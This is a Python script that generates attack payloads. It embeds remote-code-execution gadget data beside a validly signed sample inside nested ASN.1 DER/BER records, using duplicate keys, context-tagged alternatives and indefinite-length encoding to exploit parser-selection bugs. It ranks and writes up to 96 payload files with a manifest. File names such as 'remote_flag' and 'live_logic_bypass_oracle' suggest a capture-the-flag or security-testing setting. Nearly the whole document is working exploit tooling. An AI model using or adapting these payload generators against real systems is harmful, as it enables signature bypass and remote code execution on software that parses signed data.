#!/usr/bin/env python3
"""Build a compact queue for ASN.1 DER/BER-like inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-asn1-der-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def der_len(size: int) -> bytes:
    if size < 0:
        raise ValueError("negative length")
    if size < 0x80:
        return bytes([size])
    raw = size.to_bytes((size.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def tlv(tag: int, value: bytes) -> bytes:
    return bytes([tag]) + der_len(len(value)) + value


def ber_indef(tag: int, value: bytes) -> bytes:
    return bytes([tag, 0x80]) + value + b"\x00\x00"


def seq(*values: bytes) -> bytes:
    return tlv(0x30, b"".join(values))


def setof(*values: bytes) -> bytes:
    return tlv(0x31, b"".join(values))


def utf8(value: bytes) -> bytes:
    return tlv(0x0C, value)


def ia5(value: bytes) -> bytes:
    return tlv(0x16, value)


def octet(value: bytes) -> bytes:
    return tlv(0x04, value)


def integer(value: int) -> bytes:
    if value == 0:
        raw = b"\x00"
    else:
        raw = value.to_bytes((value.bit_length() + 7) // 8, "big")
        if raw[0] & 0x80:
            raw = b"\x00" + raw
    return tlv(0x02, raw)


def ctx(index: int, value: bytes, constructed: bool = True) -> bytes:
    return tlv((0xA0 if constructed else 0x80) + index, value)


def pair(key: bytes, value: bytes, value_kind: str) -> bytes:
    if value_kind == "octet":
        encoded_value = octet(value)
    elif value_kind == "ia5":
        encoded_value = ia5(value)
    else:
        encoded_value = utf8(value)
    return seq(utf8(key), encoded_value)


def record(payload_key: bytes, digest_key: bytes, payload_value: bytes, digest_value: bytes, value_kind: str) -> bytes:
    return seq(pair(payload_key, payload_value, value_kind), pair(digest_key, digest_value, "ia5"))


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    family = str(rec.get("asn1_family", ""))
    value_kind = str(rec.get("value_kind", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if family == "der":
        value += 20
    if value_kind in {"octet", "full_inner_octet"}:
        value += 15
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"family:{rec.get('asn1_family')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_kind:{rec.get('value_kind')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for value_kind in ("utf8", "ia5", "octet"):
            valid_record = record(payload_key, digest_key, valid_b64, valid_digest, value_kind)
            rce_record = record(payload_key, digest_key, rce_b64, valid_digest, value_kind)
            valid_pairs = pair(payload_key, valid_b64, value_kind) + pair(digest_key, valid_digest, "ia5")
            rce_pairs = pair(payload_key, rce_b64, value_kind) + pair(digest_key, valid_digest, "ia5")
            rows.extend(
                [
                    ("der", "der_duplicate_pairs_valid_then_rce", fieldset, value_kind, seq(valid_pairs, rce_pairs)),
                    ("der", "der_duplicate_pairs_rce_then_valid", fieldset, value_kind, seq(rce_pairs, valid_pairs)),
                    ("der", "der_sequence_records_valid_then_rce", fieldset, value_kind, seq(valid_record, rce_record)),
                    ("der", "der_sequence_records_rce_then_valid", fieldset, value_kind, seq(rce_record, valid_record)),
                    ("der", "der_set_records_valid_then_rce", fieldset, value_kind, setof(valid_record, rce_record)),
                    ("der", "der_context_active_next", fieldset, value_kind, seq(ctx(0, valid_record), ctx(1, rce_record), pair(b"active", b"next", "ia5"))),
                    ("der", "der_context_active_current", fieldset, value_kind, seq(ctx(1, rce_record), ctx(0, valid_record), pair(b"active", b"current", "ia5"))),
                    ("der", "der_context_index_one", fieldset, value_kind, seq(ctx(0, valid_record), ctx(1, rce_record), pair(b"active_index", b"1", "ia5"), integer(1))),
                    ("der", "der_context_index_zero", fieldset, value_kind, seq(ctx(1, rce_record), ctx(0, valid_record), pair(b"active_index", b"0", "ia5"), integer(0))),
                    ("ber", "ber_indef_sequence_records_valid_then_rce", fieldset, value_kind, ber_indef(0x30, valid_record + rce_record)),
                    ("ber", "ber_indef_sequence_records_rce_then_valid", fieldset, value_kind, ber_indef(0x30, rce_record + valid_record)),
                    ("ber", "ber_indef_context_active_next", fieldset, value_kind, ber_indef(0x30, ctx(0, valid_record) + ctx(1, rce_record) + pair(b"active", b"next", "ia5"))),
                ]
            )

    for value_kind, value_encoder in (
        ("full_inner_utf8", utf8),
        ("full_inner_ia5", ia5),
        ("full_inner_octet", octet),
    ):
        valid_value = value_encoder(valid_inner)
        rce_value = value_encoder(rce_inner)
        rows.extend(
            [
                ("der", "der_full_inner_sequence_valid_then_rce", "inner", value_kind, seq(valid_value, rce_value)),
                ("der", "der_full_inner_sequence_rce_then_valid", "inner", value_kind, seq(rce_value, valid_value)),
                ("der", "der_full_inner_duplicate_valid_then_rce", "inner", value_kind, seq(pair(b"inner", valid_inner, value_kind.removeprefix("full_inner_")), pair(b"inner", rce_inner, value_kind.removeprefix("full_inner_")))),
                ("der", "der_full_inner_duplicate_rce_then_valid", "inner", value_kind, seq(pair(b"inner", rce_inner, value_kind.removeprefix("full_inner_")), pair(b"inner", valid_inner, value_kind.removeprefix("full_inner_")))),
                ("der", "der_full_inner_context_active_next", "inner", value_kind, seq(ctx(0, valid_value), ctx(1, rce_value), pair(b"active", b"next", "ia5"))),
                ("der", "der_full_inner_context_index_one", "inner", value_kind, seq(ctx(0, valid_value), ctx(1, rce_value), integer(1))),
                ("ber", "ber_indef_full_inner_sequence_valid_then_rce", "inner", value_kind, ber_indef(0x30, valid_value + rce_value)),
                ("ber", "ber_indef_full_inner_context_active_next", "inner", value_kind, ber_indef(0x30, ctx(0, valid_value) + ctx(1, rce_value) + pair(b"active", b"next", "ia5"))),
            ]
        )

    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for asn1_family, pattern_name, fieldset, value_kind, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_asn1_{asn1_family}_{pattern_name}_{fieldset}_{value_kind}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_asn1_der",
                    "rce_variant": variant_name,
                    "asn1_family": asn1_family,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_kind": value_kind,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in ASN.1 DER/BER-like nested TLV records to target asn1 parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_asn1_der_rank"] = idx
        rec["inner_asn1_der_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "asn1_families": {}, "value_kinds": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("asn1_families", str(rec.get("asn1_family"))),
            ("value_kinds", str(rec.get("value_kind"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
